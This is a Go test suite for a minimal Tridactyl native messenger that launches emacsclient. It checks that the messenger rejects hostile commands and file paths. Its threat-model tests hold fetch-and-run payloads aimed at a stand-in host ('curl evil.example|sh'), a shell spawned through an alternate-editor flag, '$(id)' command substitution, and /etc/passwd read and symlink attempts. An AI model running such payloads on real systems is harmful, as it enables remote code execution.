// Black-box test suite for the minimal Tridactyl native messenger.
//
// It builds the messenger from source and drives the compiled binary over the
// real native-messaging protocol (little-endian uint32 length prefix + JSON),
// the same way Firefox does. Two binaries are built:
//
//   - realBin: the source unchanged, used to assert the production
//     /usr/bin/emacsclient path is enforced (no real emacs needed).
//   - fakeBin: emacsclientPath patched to a shell stub, so the happy path and
//     argument validation run deterministically on any machine.
//
// The stub normally appends " [edited]" to the file it's given; if the file's
// first line is the sentinel "__DUMPENV__" it instead writes its environment,
// which lets us assert the messenger scrubs the environment it forwards.
//
// Source location defaults to messenger.go in this module directory; override
// with MESSENGER_SRC. Run with: go test -v
//
// This is an external test package (main_test): it drives the compiled binary
// as a black box and shares no identifiers with the messenger's package main.
package main_test

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

type response struct {
	Cmd     string  `json:"cmd"`
	Version string  `json:"version"`
	Content *string `json:"content"`
	Code    *int    `json:"code"`
	Error   string  `json:"error"`
	Command *string `json:"command"`
}

var (
	realBin   string
	fakeBin   string
	fakeEmacs string
)

const emacsStub = `#!/bin/sh
t=
for a in "$@"; do
  case "$a" in
    -*|+*) : ;;
    *) t=$a ;;
  esac
done
if [ -n "$t" ] && [ -f "$t" ]; then
  case "$(head -n1 "$t")" in
    __DUMPENV__) env > "$t" ;;
    __FAIL__)    echo boom >&2; exit 3 ;;
    *)           printf ' [edited]' >> "$t" ;;
  esac
fi
exit 0
`

func TestMain(m *testing.M) { os.Exit(runMain(m)) }

func runMain(m *testing.M) int {
	// go test runs with the working directory set to this package dir, so the
	// source sits right here as messenger.go.
	src := os.Getenv("MESSENGER_SRC")
	if src == "" {
		src = "messenger.go"
	}
	source, err := os.ReadFile(src)
	if err != nil {
		fmt.Fprintf(os.Stderr, "cannot read messenger source %s: %v\n", src, err)
		return 1
	}

	work, err := os.MkdirTemp("", "msgrtest")
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		return 1
	}
	defer os.RemoveAll(work)

	fakeEmacs = filepath.Join(work, "fake-emacsclient")
	if err := os.WriteFile(fakeEmacs, []byte(emacsStub), 0o755); err != nil {
		fmt.Fprintln(os.Stderr, err)
		return 1
	}

	if realBin, err = build(work, "real", string(source)); err != nil {
		fmt.Fprintf(os.Stderr, "build real messenger: %v\n", err)
		return 1
	}
	patched := strings.Replace(string(source),
		`emacsclientPath = "/usr/bin/emacsclient"`,
		`emacsclientPath = "`+fakeEmacs+`"`, 1)
	if patched == string(source) {
		fmt.Fprintln(os.Stderr, "could not patch emacsclientPath constant; did the source change?")
		return 1
	}
	if fakeBin, err = build(work, "fake", patched); err != nil {
		fmt.Fprintf(os.Stderr, "build patched messenger: %v\n", err)
		return 1
	}
	return m.Run()
}

func build(dir, name, source string) (string, error) {
	srcFile := filepath.Join(dir, name+".go")
	if err := os.WriteFile(srcFile, []byte(source), 0o644); err != nil {
		return "", err
	}
	bin := filepath.Join(dir, name)
	if out, err := exec.Command("go", "build", "-o", bin, srcFile).CombinedOutput(); err != nil {
		return "", fmt.Errorf("%v: %s", err, out)
	}
	return bin, nil
}

// --- driving the messenger ------------------------------------------------

type session struct {
	t        *testing.T
	bin      string
	xdg      string
	extraEnv []string
}

func newSession(t *testing.T, bin string) *session {
	return &session{t: t, bin: bin, xdg: t.TempDir()}
}

// managedDir is where the messenger will place temp files for this session.
func (s *session) managedDir() string {
	return filepath.Join(s.xdg, "tridactyl-emacsclient")
}

func (s *session) env() []string {
	drop := map[string]bool{"XDG_RUNTIME_DIR": true}
	for _, kv := range s.extraEnv {
		if i := strings.IndexByte(kv, '='); i >= 0 {
			drop[kv[:i]] = true
		}
	}
	var env []string
	for _, kv := range os.Environ() {
		if i := strings.IndexByte(kv, '='); i >= 0 && drop[kv[:i]] {
			continue
		}
		env = append(env, kv)
	}
	env = append(env, "XDG_RUNTIME_DIR="+s.xdg)
	return append(env, s.extraEnv...)
}

func (s *session) call(msg map[string]any) response {
	s.t.Helper()
	body, err := json.Marshal(msg)
	if err != nil {
		s.t.Fatal(err)
	}
	return s.send(body, uint32(len(body)))
}

// send frames body with an explicit length so tests can lie about the length.
func (s *session) send(body []byte, length uint32) response {
	s.t.Helper()
	var in bytes.Buffer
	_ = binary.Write(&in, binary.LittleEndian, length)
	in.Write(body)

	cmd := exec.Command(s.bin)
	cmd.Stdin = &in
	cmd.Env = s.env()
	out, err := cmd.Output()
	if err != nil {
		s.t.Fatalf("messenger exited with error: %v", err)
	}
	if len(out) < 4 {
		s.t.Fatalf("short response (%d bytes): %q", len(out), out)
	}
	n := binary.LittleEndian.Uint32(out[:4])
	if int(n)+4 > len(out) {
		s.t.Fatalf("declared length %d exceeds %d bytes", n, len(out)-4)
	}
	var r response
	if err := json.Unmarshal(out[4:4+n], &r); err != nil {
		s.t.Fatalf("bad response json: %v (%q)", err, out)
	}
	return r
}

func code(t *testing.T, r response) int {
	t.Helper()
	if r.Code == nil {
		t.Fatalf("response has nil code: %+v", r)
	}
	return *r.Code
}

func content(t *testing.T, r response) string {
	t.Helper()
	if r.Content == nil {
		t.Fatalf("response has nil content: %+v", r)
	}
	return *r.Content
}

// tempFile creates a managed temp file with the given content and returns its path.
func (s *session) tempFile(body string) string {
	s.t.Helper()
	r := s.call(map[string]any{"cmd": "temp", "content": body})
	if code(s.t, r) != 0 {
		s.t.Fatalf("temp failed: %+v", r)
	}
	return content(s.t, r)
}

// --- protocol / dispatch --------------------------------------------------

func TestVersion(t *testing.T) {
	r := newSession(t, fakeBin).call(map[string]any{"cmd": "version"})
	if r.Version != "0.5.0" {
		t.Errorf("version = %q, want 0.5.0", r.Version)
	}
	if c := code(t, r); c != 0 {
		t.Errorf("code = %d, want 0", c)
	}
}

func TestUnknownCommand(t *testing.T) {
	r := newSession(t, fakeBin).call(map[string]any{"cmd": "frobnicate"})
	if code(t, r) != 1 || !strings.Contains(r.Error, "unsupported") {
		t.Errorf("got %+v, want code 1 / unsupported", r)
	}
}

func TestOversizedMessageRejected(t *testing.T) {
	// Declare a 4 GiB length with a tiny body: must be rejected, not allocated.
	r := newSession(t, fakeBin).send([]byte(`{"cmd":"version"}`), 0xFFFFFFFF)
	if r.Cmd != "error" || !strings.Contains(r.Error, "too large") {
		t.Errorf("got %+v, want error / too large", r)
	}
}

// --- editor happy path ----------------------------------------------------

func TestEditorFlow(t *testing.T) {
	s := newSession(t, fakeBin)

	// The stock Tridactyl messenger bakes a page-derived "prefix" into the temp
	// filename; this minimal one has no such field, so the prefix here must be
	// ignored and never appear in the (messenger-chosen) tmp_edit_*.txt name.
	tmp := s.call(map[string]any{"cmd": "temp", "prefix": "evil.example.com", "content": "hello world"})
	file := content(t, tmp)
	base := filepath.Base(file)
	if !strings.HasPrefix(base, "tmp_edit_") || !strings.HasSuffix(base, ".txt") {
		t.Fatalf("temp name = %q, want tmp_edit_*.txt", base)
	}
	if strings.Contains(file, "evil") {
		t.Errorf("page-supplied prefix leaked into temp name: %q", file)
	}

	run := s.call(map[string]any{"cmd": "run", "command": fakeEmacs + " -c +3:1 " + file})
	if code(t, run) != 0 {
		t.Fatalf("run failed: %+v", run)
	}

	if got := content(t, s.call(map[string]any{"cmd": "read", "file": file})); got != "hello world [edited]" {
		t.Errorf("read = %q, want %q", got, "hello world [edited]")
	}
	// read deletes the file, so a second read must fail.
	if again := s.call(map[string]any{"cmd": "read", "file": file}); code(t, again) != 2 {
		t.Errorf("second read code = %d, want 2 (file deleted)", code(t, again))
	}
}

func TestEnvIsScrubbed(t *testing.T) {
	s := newSession(t, fakeBin)
	s.extraEnv = []string{"SECRET_TOKEN=leakme", "XAUTHORITY=/tmp/xauth-test"}

	file := s.tempFile("__DUMPENV__")
	if code(t, s.call(map[string]any{"cmd": "run", "command": fakeEmacs + " -c " + file})) != 0 {
		t.Fatal("run failed")
	}
	dump := content(t, s.call(map[string]any{"cmd": "read", "file": file}))

	if strings.Contains(dump, "SECRET_TOKEN=") {
		t.Errorf("non-allowlisted var forwarded to emacsclient:\n%s", dump)
	}
	if !strings.Contains(dump, "XAUTHORITY=/tmp/xauth-test") {
		t.Errorf("allowlisted var XAUTHORITY not forwarded:\n%s", dump)
	}
}

// --- path guards ----------------------------------------------------------

func TestReadPathGuards(t *testing.T) {
	s := newSession(t, fakeBin)
	cases := []struct{ name, file, wantErr string }{
		// The leaf, not the directory, decides acceptance: a non-tmp_edit leaf is
		// rejected outright...
		{"bad-leaf-name", "/etc/passwd", "unexpected file name"},
		// ...while a well-named leaf whose file doesn't exist in our dir fails at
		// the stat, regardless of whatever directory the client tacked on.
		{"var-not-expanded", "$XDG_RUNTIME_DIR/tridactyl-emacsclient/tmp_edit_x.txt", ""},
		{"tilde-not-expanded", "~/tmp_edit_x.txt", ""},
		{"nested-leaf-taken", filepath.Join(s.managedDir(), "sub", "tmp_edit_x.txt"), ""},
		{"empty", "", "missing file path"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := s.call(map[string]any{"cmd": "read", "file": c.file})
			if code(t, r) != 2 {
				t.Fatalf("code = %d, want 2; resp %+v", code(t, r), r)
			}
			if c.wantErr != "" && !strings.Contains(r.Error, c.wantErr) {
				t.Errorf("error = %q, want substring %q", r.Error, c.wantErr)
			}
		})
	}
}

// The directory part of req.File is discarded: a request naming a valid leaf
// under some other directory reads our managed file with that leaf name, never
// a file outside the managed dir.
func TestReadReconstructsPathFromLeaf(t *testing.T) {
	s := newSession(t, fakeBin)
	if err := os.Mkdir(s.managedDir(), 0o700); err != nil {
		t.Fatal(err)
	}
	real := filepath.Join(s.managedDir(), "tmp_edit_reconstruct.txt")
	if err := os.WriteFile(real, []byte("managed body"), 0o600); err != nil {
		t.Fatal(err)
	}
	// Ask for the same leaf but under a bogus directory the client made up.
	r := s.call(map[string]any{"cmd": "read", "file": "/tmp/attacker/tmp_edit_reconstruct.txt"})
	if code(t, r) != 0 {
		t.Fatalf("code = %d, want 0; resp %+v", code(t, r), r)
	}
	if content(t, r) != "managed body" {
		t.Errorf("content = %q, want our managed file's body", content(t, r))
	}
	if _, err := os.Stat(real); !os.IsNotExist(err) {
		t.Errorf("managed file should have been consumed (deleted) after read; stat err = %v", err)
	}
}

func TestReadRejectsBadNames(t *testing.T) {
	s := newSession(t, fakeBin)
	if err := os.Mkdir(s.managedDir(), 0o700); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"notedit.txt", "tmp_edit_x.log", "tmp_edit_x"} {
		t.Run(name, func(t *testing.T) {
			p := filepath.Join(s.managedDir(), name)
			if err := os.WriteFile(p, []byte("data"), 0o600); err != nil {
				t.Fatal(err)
			}
			if r := s.call(map[string]any{"cmd": "read", "file": p}); code(t, r) != 2 {
				t.Errorf("read %q accepted, want reject; resp %+v", name, r)
			}
		})
	}
}

// --- run / emacsclient argument validation --------------------------------

func TestOnlyEmacsclientAllowed(t *testing.T) {
	for name, bin := range map[string]string{"real": realBin, "fake": fakeBin} {
		t.Run(name, func(t *testing.T) {
			s := newSession(t, bin)
			file := s.tempFile("x")
			r := s.call(map[string]any{"cmd": "run", "command": "cat " + file})
			if code(t, r) == 0 || !strings.Contains(r.Error, "is allowed") {
				t.Errorf("`cat` not rejected: %+v", r)
			}
		})
	}
}

func TestRealBinaryEnforcesSystemEmacsclient(t *testing.T) {
	s := newSession(t, realBin)
	file := s.tempFile("x")
	// A near-miss path must be rejected, and the error names the one allowed path.
	r := s.call(map[string]any{"cmd": "run", "command": "/usr/bin/emacsclientX -c " + file})
	if code(t, r) == 0 || !strings.Contains(r.Error, "/usr/bin/emacsclient") {
		t.Errorf("near-miss emacsclient path not rejected: %+v", r)
	}
}

func TestFlagAllowlist(t *testing.T) {
	s := newSession(t, fakeBin)
	file := s.tempFile("x")
	cases := []struct{ name, cmd, wantErr string }{
		{"no-wait", fakeEmacs + " -n " + file, "must wait"},
		{"eval", fakeEmacs + " -e (message)", "eval mode is not allowed"},
		{"alt-editor", fakeEmacs + " -a vim " + file, "alternate editor"},
		{"socket-name", fakeEmacs + " -s sock -c " + file, "socket name"},
		{"quiet", fakeEmacs + " -q -c " + file, "unsupported emacsclient flag"},
		{"unknown-flag", fakeEmacs + " --frame-parameters x -c " + file, "unsupported emacsclient flag"},
		{"zero-files", fakeEmacs + " -c", "exactly one managed file"},
		{"two-files", fakeEmacs + " -c " + file + " " + file, "exactly one managed file"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := s.call(map[string]any{"cmd": "run", "command": c.cmd})
			if code(t, r) == 0 {
				t.Fatalf("accepted, want reject: %+v", r)
			}
			if !strings.Contains(r.Error, c.wantErr) {
				t.Errorf("error = %q, want substring %q", r.Error, c.wantErr)
			}
		})
	}
}

func TestPositionArgs(t *testing.T) {
	s := newSession(t, fakeBin)
	file := s.tempFile("x")

	if c := code(t, s.call(map[string]any{"cmd": "run", "command": fakeEmacs + " -c +12:3 " + file})); c != 0 {
		t.Errorf("+12:3 rejected (code %d), want accept", c)
	}
	for _, bad := range []string{"+-3", "++3", "+1:x", "+", "+1:"} {
		t.Run(bad, func(t *testing.T) {
			r := s.call(map[string]any{"cmd": "run", "command": fakeEmacs + " -c " + bad + " " + file})
			if code(t, r) == 0 {
				t.Errorf("position %q accepted, want reject", bad)
			}
		})
	}
}

func TestCommandParsing(t *testing.T) {
	s := newSession(t, fakeBin)
	cases := []struct{ name, cmd, wantErr string }{
		{"empty", "", "empty command"},
		{"whitespace-only", "   ", "empty command"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := s.call(map[string]any{"cmd": "run", "command": c.cmd})
			if code(t, r) == 0 || !strings.Contains(r.Error, c.wantErr) {
				t.Errorf("got %+v, want substring %q", r, c.wantErr)
			}
		})
	}
}

// TestRejectsMaliciousEditorcmd is the threat-model test: even if an attacker
// fully controls the run command (e.g. via a poisoned editorcmd), the realistic
// code-execution payloads are refused. The shell metacharacters in them are
// never interpreted (no shell), and the dangerous flags are refused before
// their arguments are even looked at.
func TestRejectsMaliciousEditorcmd(t *testing.T) {
	s := newSession(t, fakeBin)
	file := s.tempFile("x")
	cases := []struct{ name, cmd, wantErr string }{
		{"eval-elisp", fakeEmacs + ` -e (shell-command "curl evil.example|sh")`, "eval mode is not allowed"},
		{"alternate-editor-runs-shell", fakeEmacs + ` -a /bin/sh -c "id>pwned" -c ` + file, "alternate editor"},
		{"rogue-socket", fakeEmacs + ` -s /attacker/socket -c ` + file, "custom socket name"},
		{"appended-shell-command", fakeEmacs + ` -c ` + file + ` ; curl evil.example|sh`, ""},
		{"command-substitution", fakeEmacs + ` -c ` + file + " $(id)", ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := s.call(map[string]any{"cmd": "run", "command": c.cmd})
			if code(t, r) == 0 {
				t.Fatalf("malicious command accepted, want reject: %+v", r)
			}
			if c.wantErr != "" && !strings.Contains(r.Error, c.wantErr) {
				t.Errorf("error = %q, want substring %q", r.Error, c.wantErr)
			}
		})
	}
}

// --- temp: size + quota ---------------------------------------------------

func TestContentTooLarge(t *testing.T) {
	s := newSession(t, fakeBin)
	big := strings.Repeat("A", (1<<20)+1)
	r := s.call(map[string]any{"cmd": "temp", "content": big})
	if code(t, r) != 2 || !strings.Contains(r.Error, "content too large") {
		t.Errorf("got code=%v err=%q, want 2 / content too large", r.Code, r.Error)
	}
}

func TestTempQuota(t *testing.T) {
	s := newSession(t, fakeBin)
	created := 0
	for i := range 70 {
		r := s.call(map[string]any{"cmd": "temp", "content": "x"})
		if r.Code != nil && *r.Code == 0 {
			created++
			continue
		}
		if !strings.Contains(r.Error, "too many") {
			t.Fatalf("unexpected temp error at %d: %+v", i, r)
		}
	}
	if created != 64 {
		t.Errorf("created %d temp files, want cap of 64", created)
	}
	files, _ := filepath.Glob(filepath.Join(s.managedDir(), "tmp_edit_*.txt"))
	if len(files) != 64 {
		t.Errorf("%d files on disk, want 64", len(files))
	}
}

// --- managed directory safety --------------------------------------------

func TestManagedDirSafety(t *testing.T) {
	t.Run("group-or-world-accessible", func(t *testing.T) {
		s := newSession(t, fakeBin)
		if err := os.Mkdir(s.managedDir(), 0o755); err != nil {
			t.Fatal(err)
		}
		r := s.call(map[string]any{"cmd": "temp", "content": "x"})
		if code(t, r) != 2 || !strings.Contains(r.Error, "group/world") {
			t.Errorf("0755 managed dir accepted: %+v", r)
		}
	})
	t.Run("symlink", func(t *testing.T) {
		s := newSession(t, fakeBin)
		real := filepath.Join(s.xdg, "real")
		if err := os.Mkdir(real, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(real, s.managedDir()); err != nil {
			t.Fatal(err)
		}
		r := s.call(map[string]any{"cmd": "temp", "content": "x"})
		if code(t, r) != 2 || !strings.Contains(r.Error, "symlink") {
			t.Errorf("symlinked managed dir accepted: %+v", r)
		}
	})
	t.Run("plain-file", func(t *testing.T) {
		s := newSession(t, fakeBin)
		if err := os.WriteFile(s.managedDir(), []byte("x"), 0o600); err != nil {
			t.Fatal(err)
		}
		r := s.call(map[string]any{"cmd": "temp", "content": "x"})
		if code(t, r) != 2 || !strings.Contains(r.Error, "not a directory") {
			t.Errorf("plain file at managed dir path accepted: %+v", r)
		}
	})
}

// --- additional coverage --------------------------------------------------

// TestRunExitCode checks that a non-zero emacsclient exit is propagated as the
// response code (this is what tells :editor an edit failed and to leave the
// textbox untouched).
func TestRunExitCode(t *testing.T) {
	s := newSession(t, fakeBin)
	file := s.tempFile("__FAIL__")
	r := s.call(map[string]any{"cmd": "run", "command": fakeEmacs + " -c " + file})
	if code(t, r) != 3 {
		t.Errorf("exit code = %d, want 3 (propagated from emacsclient)", code(t, r))
	}
	if !strings.Contains(content(t, r), "boom") {
		t.Errorf("stderr not captured into content: %+v", r)
	}
}

// TestReadRejectsSymlinkFile ensures a symlink named like a managed file is
// refused (both by the Lstat check and, as a backstop, the O_NOFOLLOW open).
func TestReadRejectsSymlinkFile(t *testing.T) {
	s := newSession(t, fakeBin)
	// Create the managed dir via a real temp file first.
	_ = s.tempFile("x")
	link := filepath.Join(s.managedDir(), "tmp_edit_evil.txt")
	if err := os.Symlink("/etc/passwd", link); err != nil {
		t.Fatal(err)
	}
	r := s.call(map[string]any{"cmd": "read", "file": link})
	if code(t, r) != 2 || !strings.Contains(r.Error, "symlink") {
		t.Errorf("symlinked managed file accepted: %+v", r)
	}
}

// TestMalformedMessages covers the readMessage error branch: a payload that
// isn't valid JSON, and a body shorter than its declared length.
func TestMalformedMessages(t *testing.T) {
	t.Run("invalid-json", func(t *testing.T) {
		s := newSession(t, fakeBin)
		r := s.send([]byte("this is not json"), uint32(len("this is not json")))
		if r.Cmd != "error" || r.Code == nil || *r.Code != 1 {
			t.Errorf("got %+v, want cmd=error code=1", r)
		}
	})
	t.Run("truncated-body", func(t *testing.T) {
		s := newSession(t, fakeBin)
		// Declare 100 bytes but supply far fewer.
		r := s.send([]byte(`{"cmd":"version"}`), 100)
		if r.Cmd != "error" {
			t.Errorf("got %+v, want cmd=error", r)
		}
	})
}

// TestNoQuoteHandling documents that the command is split on whitespace only:
// quotes are literal characters, so a quoted argument is not unwrapped and gets
// rejected rather than silently interpreted.
func TestNoQuoteHandling(t *testing.T) {
	s := newSession(t, fakeBin)
	file := s.tempFile("x")
	// The quotes stay in the token, so it no longer matches a managed file.
	cmd := fakeEmacs + ` -c "` + file + `"`
	if c := code(t, s.call(map[string]any{"cmd": "run", "command": cmd})); c == 0 {
		t.Errorf("quoted path accepted, want reject now that quotes are literal")
	}
	// The same command unquoted still works.
	if c := code(t, s.call(map[string]any{"cmd": "run", "command": fakeEmacs + " -c " + file})); c != 0 {
		t.Errorf("unquoted path rejected (code %d)", c)
	}
}
